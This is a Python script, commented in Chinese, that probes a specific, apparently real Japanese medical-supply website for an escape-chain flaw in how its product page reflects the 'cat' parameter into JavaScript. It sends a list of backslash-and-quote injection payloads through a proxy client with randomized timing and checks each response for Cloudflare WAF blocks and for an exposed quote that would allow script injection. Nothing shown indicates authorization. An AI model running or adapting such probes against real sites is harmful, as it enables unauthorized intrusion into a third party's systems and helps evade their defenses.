"""验证"转义链断裂"：服务端把 ' 转成 \\' 、 " 转成 \\" ，但若不转义 \\ 本身，
那么输入 \\' 会变成 \\\\' ，其中反斜杠被吃掉，引号裸露 -> 逃逸成立。

判定信号：JS 里出现 `\\\\'`（反斜杠被吃）或 `\\\\"`。
"""
import re
import sys
from urllib.parse import quote

sys.path.insert(0, "/mnt/c/Heisenberg")
sys.stdout.reconfigure(encoding="utf-8")
from shield.proxy import Client

B = "https://marutaka-iryo.co.jp"
BASE = "/Form/Product/ProductDetail.aspx?shop=0&pid=B53511&bid=main&cat="

CANDS = [
    ("A bs+sq",       "\\'"),
    ("B bs+bs+sq",    "\\\\'"),
    ("C sq+bs",       "'\\"),
    ("D bs+dq",       '\\"'),
    ("E bs+bs+dq",    '\\\\"'),
    ("F sq+bs+sq",    "'\\'"),
    ("G bs+sq+semi",  "\\';"),
    ("H bs+sq+bs",    "\\'\\"),
    ("I only bs",     "\\"),
    ("J bs2",         "\\\\"),
]

c = Client(rotate_every=0, min_gap=0.4, max_gap=0.9)
c.new_session()
c.get(B + "/", fetch_site="none")

for name, p in CANDS:
    url = B + BASE + quote(p, safe="")
    try:
        r = c.get(url, fetch_site="same-origin", referer=B + "/")
    except Exception as e:
        print(f"  {name:14} EXC")
        continue
    t = r.text
    if "cf-alert" in t:
        print(f"  {name:14} WAF-BLOCK")
        continue
    m = re.search(r"'cat'\s*:\s*'([^']*)'", t)
    jsval = m.group(1) if m else None
    # 关键判定：JS 值里出现偶数个反斜杠 + 引号 = 引号裸露
    leaked = False
    if jsval:
        # 统计末尾连续反斜杠
        tail_bs = len(jsval) - len(jsval.rstrip("\\"))
        leaked = tail_bs % 2 == 1  # 奇数个反斜杠会把闭合引号吃掉
    print(f"  {name:14} {r.status:3} jsval={jsval!r:14} leaked={leaked}")
